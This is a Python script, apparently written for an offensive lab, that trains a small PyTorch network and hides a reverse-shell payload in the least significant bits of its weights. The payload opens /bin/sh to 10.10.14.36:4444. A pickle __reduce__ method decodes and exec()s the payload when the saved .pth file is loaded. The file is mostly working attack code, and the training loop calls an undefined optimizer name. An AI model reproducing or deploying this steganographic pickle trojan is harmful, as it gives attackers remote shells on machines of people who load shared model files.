import torch
import torch.nn as nn
import torch.optim as optim
from torch.utils.data import TensorDataset, DataLoader
import numpy as np
import os

SEED = 1337


class SimpleNet(nn.Module):
    def __init__(self, input_size, hidden_size, output_size):
        super(SimpleNet, self).__init__()
        self.fc1 = nn.Linear(input_size, hidden_size)
        self.relu = nn.ReLU()
        self.fc2 = nn.Linear(hidden_size, output_size)
        self.large_layer = nn.Linear(hidden_size, hidden_size * 5)

    def forward(self, x):
        x = self.fc1(x)
        x = self.relu(x)
        x = self.fc2(x)
        return x

target_model = SimpleNet(input_size=10, hidden_size=64, output_size=1)


X_train = torch.randn(100, 10)
true_weights = torch.randn(10, 1)
y_train = X_train @ true_weights + torch.randn(100, 1) * 0.5
dataset = TensorDataset(X_train, y_train)
dataloader = DataLoader(dataset, batch_size=16)

funcion_perdida = nn.MSELoss()
optimizer = optim.Adam(target_model.parameters(), lr=0.01)

num_epochs = 5 
target_model.train() 
for epoch in range(num_epochs):
    perdida_promedio_por_epoca = 0.0
    for inputs, etiquetas in dataloader:
        optimizer.zero_grad()
        predicciones = target_model(inputs)
        perdida_promedio = funcion_perdida(predicciones, etiquetas)
        perdida_promedio.backward()
        optimizador.step()
        perdida_promedio_por_epoca += perdida_promedio.item()

HOST_IP = "10.10.14.36"
LISTENER_PORT = 4444
payload = f"""import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
s.connect(("{HOST_IP}",{LISTENER_PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")"""
payload = payload.encode("utf-8")
print(f"La cantidad de bytes que ocupa el payload: {len(payload)}")

n_parametros = []
for nombres_capa,valor_parametros in target_model.state_dict().items():
     n_parametros.append(valor_parametros.numel())
max = n_parametros[0]
indice = 0
for i in n_parametros[1:]:
    if i > max:
        max = i
        indice += 1
capa_max_parametro = ""
for nombre_capa,valor_parametros in target_model.state_dict().items():
    if max == valor_parametros.numel():
        capa_max_parametro = nombre_capa
        print(f"La capa {capa_max_parametro} tiene la mayor cantidad de parametros: {max}")
        tensor_parametros = valor_parametros
        
n_lsb = 3        
tensor_parametros = tensor_parametros.flatten()
array_parametros = tensor_parametros.detach().cpu().numpy() 
capacidad_almacenamiento = (len(array_parametros) * n_lsb) // 8
print(f"""La cantidad de bytes que podemos almacenar en los tres bits menos significativos de los parametros de la 
capa {capa_max_parametro}: {capacidad_almacenamiento}""")

if capacidad_almacenamiento < len(payload):
    print(f"""No es posible inyectar en los {n_lsb} bits menos significativos de los parametros de la capa {capa_max_parametro}""")
else:
    print("Si es posible realizar la inyeccion del payload en los bits menos significativos de los parametros del modlo")

longitud_payload = len(payload).to_bytes(4,byteorder="big")+payload
bytes_payload = np.frombuffer(longitud_payload,dtype=np.uint8)
bits_payload = np.unpackbits(bytes_payload)
array_parametros_modificado = array_parametros.astype(">f4").copy()

contador = 0
n_bits_payload = len(bits_payload)
for j in range(len(array_parametros_modificado)):
    if contador >= n_bits_payload:
        break
    bytes_parametro = array_parametros_modificado[j:j+1].view(np.uint8)
    bits_parametro = np.unpackbits(bytes_parametro)
    for i in range(n_lsb):
        if contador >= n_bits_payload:
            break
        bits_parametro[31-i] = bits_payload[contador]
        contador +=1
    array_parametros_modificado[j:j+1] = np.packbits(bits_parametro).view(">f4")

class Clase_Maliciosa:
    def __init__(self, array_parametros_modificado, n_lsb):
        self.array = array_parametros_modificado
        self.n_lsb = n_lsb

    def __reduce__(self):
        secuencia_bytes = self.array.tobytes()
        code = ("import numpy as np\n"
        f"arr = np.frombuffer({repr(secuencia_bytes)}, dtype='>f4')\n"
        f"n_lsb = {self.n_lsb}\n"
        "bits = []\n"
        "for val in arr:\n"
        "    b = np.array([val], dtype='>f4').view(np.uint8)\n"
        "    ub = np.unpackbits(b)\n"
        "    for i in range(n_lsb):\n"
        "        bits.append(ub[31 - i])\n"
        "data = np.packbits(np.array(bits, dtype=np.uint8)).tobytes()\n"
        "length = int.from_bytes(data[:4], 'big')\n"
        "texto = data[4:4 + length].decode('utf-8')\n"
        "exec(texto)\n"
        )
        return (exec, (code,))
modelo = Clase_Maliciosa(array_parametros_modificado=array_parametros_modificado,n_lsb=n_lsb)
torch.save(modelo, "archivo_malicioso.pth")
